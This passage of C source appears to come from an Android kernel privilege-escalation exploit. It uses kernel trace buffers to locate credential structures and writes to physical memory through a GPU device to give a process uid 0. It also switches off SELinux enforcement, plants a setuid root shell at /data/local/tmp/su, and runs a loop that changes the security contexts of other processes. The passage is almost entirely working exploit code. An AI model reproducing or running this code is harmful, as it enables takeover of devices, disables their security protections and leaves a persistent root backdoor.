                printf("dsid=%d uesid=%d final_ctx=%s",dsid,uesid,ctx);
                tW("tracing_on","0");
                tW("events/kmem/kmem_cache_alloc/enable","0");
                tW("events/kmem/kmalloc/enable","0");
                /* plant server: dumpstate/update_engine/init have NO
                 * gfx_device ioctl so the child can never wdat its own
                 * blob. We stay alive in shell domain (gal3d works) and
                 * execute "PLANT <sid>" requests from shm slot @6144. */
                printf("\nPLANT_SERVER bp=%x\n",bp);
                unsigned lastp=0;
                for(;;){ usleep(80000);
                    int h=open("/dev/amp/shm",O_RDONLY); char pb2[1024]={0};
                    if(h<0)continue;
                    pread(h,pb2,1023,8192); close(h);
                    char*p=strstr(pb2,"PLANT ");
                    if(!p)continue;
                    unsigned sid=strtoul(p+6,0,10);
                    if(sid==lastp)continue;
                    lastp=sid;
                    plant_sid(bp,sid);
                }
                return 0;
            }
        } else printf("no cred ptr\n");
        /* secondary: self-root the PARENT -> it does privileged ops directly */
        if(pva){
            unsigned pp=(unsigned)(pva-0xffffffc000000000UL);
            for(int try=0;try<6&&getuid()!=0;try++){
                thrash(); root_cred(pp); thrash(); usleep(40000);
            }
            printf("parent va=%lx phys=%08x uid=%d\n",pva,pp,getuid());
            if(getuid()==0){
                /* anti-revert settle+rewrite (same dirty-writeback risk) */
                usleep(150000); thrash(); root_cred(pp); thrash(); usleep(30000);
                char ctx[64]={0};
                if(pbva){ unsigned bp=(unsigned)(pbva-0xffffffc000000000UL);
                    int bs=-9;
                    for(int bt=0;bt<40;bt++){
                        mthrash(); bs=wdat(bp+4,1); mthrash(); usleep(10000);
                        FILE*a=fopen("/proc/self/attr/current","r");
                        if(a){ctx[0]=0;if(!fgets(ctx,sizeof ctx,a))ctx[0]=0;fclose(a);}
                        if(strstr(ctx,"kernel"))break;
                    }
                    printf("blob hammer bp=%08x last_bs=%d\n",bp,bs);
                }
                printf("*** PARENT ROOT ctx=%s -> self post-root\n",ctx);
                unsigned long se=ksym(" selinux_enforcing");
                if(se){ unsigned p2=kva2phys(se); thrash(); wdat(p2,0); thrash();
                        usleep(30000); wdat(p2,0); thrash(); }
                int e=open("/sys/fs/selinux/enforce",O_WRONLY);
                if(e>=0){ write(e,"0",1); close(e); }
                int m=open("/data/local/tmp/rootproof",O_WRONLY|O_CREAT|O_TRUNC,0644);
                if(m>=0){ write(m,"PARENT\n",7); close(m); }
                cp_file("/system/bin/sh","/data/local/tmp/su",04755);
                printf("post-root done\n");
                tW("tracing_on","0");                /* stop tracing: kernel-wide slab logging
                                                       churn may be what kills the box */
                tW("events/kmem/kmem_cache_alloc/enable","0");
                tW("events/kmem/kmalloc/enable","0");
                return 0;
            }
        }
        /* re-arm: clear buffer, flag child -> fresh cred batch -> fresh live ptr */
        tW("trace","x");                           /* write to trace resets ring buffer */
        tW("tracing_on","1");
        char rf[64]; snprintf(rf,sizeof rf,"/data/local/tmp/ra%d",cp);
        int f=open(rf,O_WRONLY|O_CREAT,0644); if(f>=0)close(f);
        usleep(500000);                            /* child polls at 200ms */
        tW("tracing_on","0");
    }
    tW("tracing_on","1");
    kill(cp,SIGKILL); waitpid(cp,0,0);
    printf("FAILED: child never became uid=0\n");
    return 1;
}
